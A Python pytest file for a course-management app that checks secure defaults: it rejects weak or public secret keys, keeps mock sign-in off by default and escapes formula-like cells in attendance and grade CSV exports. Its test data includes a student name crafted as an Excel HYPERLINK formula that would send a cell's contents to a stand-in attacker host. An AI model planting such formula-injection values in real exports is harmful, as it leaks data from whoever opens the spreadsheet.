"""Safe defaults: the server refuses a public secret with real sign-in, mock sign-in is off unless asked for,
and CSV exports don't let a name run as an Excel formula."""
import importlib

import pytest

from moodleplus import ConfigError, create_app
from moodleplus.config import Config
from moodleplus.services.attendance import AttendanceReport, AttendanceService
from moodleplus.services.courses import EnrollmentService
from moodleplus.services.gradebook import Gradebook
from moodleplus.services.spreadsheet import safe_cell
from moodleplus.services.tokens import AudioTokenService, TokenClock
from moodleplus.services.users import UserService

from .fakes import FakeClock

STRONG = "a" * 64
EVIL_NAME = '=HYPERLINK("http://evil.example/?"&B2,"click")'


def _real_app(tmp_path, **overrides):
    """An app with Google-only sign-in, as it runs for real (not in test mode)."""
    settings = dict(DATABASE=str(tmp_path / "a.db"), UPLOAD_DIR=str(tmp_path / "u"), MOCK_AUTH=False,
                    GOOGLE_CLIENT_ID="x.apps.googleusercontent.com", START_JOB_RUNNER=False, TESTING=False)
    settings.update(overrides)
    return create_app(Config, **settings)


@pytest.mark.parametrize("secret", ["", "dev-secret-change-me", "change-me-to-a-long-random-string", "short"])
def test_real_sign_in_refuses_a_missing_public_or_short_secret(tmp_path, secret):
    with pytest.raises(ConfigError, match="SECRET_KEY"):
        _real_app(tmp_path, SECRET_KEY=secret)


def test_real_sign_in_starts_with_a_strong_secret(tmp_path):
    assert _real_app(tmp_path, SECRET_KEY=STRONG).config["MOCK_AUTH"] is False


def test_mock_sign_in_is_off_when_the_setting_is_missing(monkeypatch):
    import moodleplus.config as config

    monkeypatch.delenv("MOCK_AUTH", raising=False)
    try:
        assert importlib.reload(config).Config.MOCK_AUTH is False
    finally:
        importlib.reload(config)


@pytest.mark.parametrize("text", ["=1+1", "+1", "-1", "@SUM(A1)", "\tx", "\rx"])
def test_text_that_excel_reads_as_a_formula_gets_an_apostrophe(text):
    assert safe_cell(text) == "'" + text


@pytest.mark.parametrize("value", ["יעל ברק", "50%", "", 87, -3, None])
def test_other_cells_stay_as_they_are(value):
    assert safe_cell(value) == value


def _evil_student(db, course):
    student = UserService(db).create("evil@test.ac.il", EVIL_NAME, "student")
    EnrollmentService(db).enroll(course.id, student)
    return student


def test_attendance_csv_does_not_export_a_formula(db, people):
    course, lecturer = people["course"], people["lecturer"]
    student = _evil_student(db, course)
    clock = FakeClock(1_000_000)
    service = AttendanceService(db, AudioTokenService("test-secret", clock), clock)
    service.open_sample(course.id, 1, 60, lecturer)
    lesson = service.lessons(course.id)[0]

    text = AttendanceReport(service).to_csv(lesson, [student]).decode("utf-8-sig")

    assert "\"'=HYPERLINK(" in text
    assert "\n\"=HYPERLINK(" not in text


def test_grades_csv_does_not_export_a_formula(db, people):
    _evil_student(db, people["course"])

    text = Gradebook(db).to_csv(people["course"].id).decode("utf-8-sig")

    assert "\"'=HYPERLINK(" in text
